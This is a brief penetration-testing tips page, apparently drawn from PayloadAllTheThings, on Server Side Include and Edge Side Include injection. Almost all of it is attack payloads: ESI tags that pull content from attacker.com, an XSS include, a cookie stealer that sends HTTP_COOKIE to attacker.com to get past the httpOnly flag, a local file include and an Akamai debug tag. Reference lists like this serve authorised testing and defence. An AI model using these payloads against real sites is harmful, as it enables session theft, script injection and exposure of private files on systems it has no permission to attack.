# SSI — Tips

2 tips, payloads and methodology notes.

## Ssi

Edge Side Includes (ESI) // Basic detection hello // If previous is reflected as "hello", it's vulnerable // Blind detection <esi:include src=http://attacker.com> // XSS Exploitation Example <esi:include src=http://attacker.com/XSSPAYLOAD.html> // Cookie Stealer (bypass httpOnly flag) <esi:include src=http://attacker.com/?cookie_stealer.php?=$(HTTP_COOKIE)> // Introduce private local files (Not LFI per se) <esi:include src="supersecret.txt"> // Valid for Akamai, sends debug information in the response <esi:debug/>

---

## Server Side Include Injection

> Server Side Includes (SSI) are directives that are placed in HTML pages and evaluated on the server while the pages are being served. They let you add dynamically generated content to an existing HTML page, without having to serve the entire page via a CGI program, or other dynamic technology.

> Source: PayloadAllTheThings
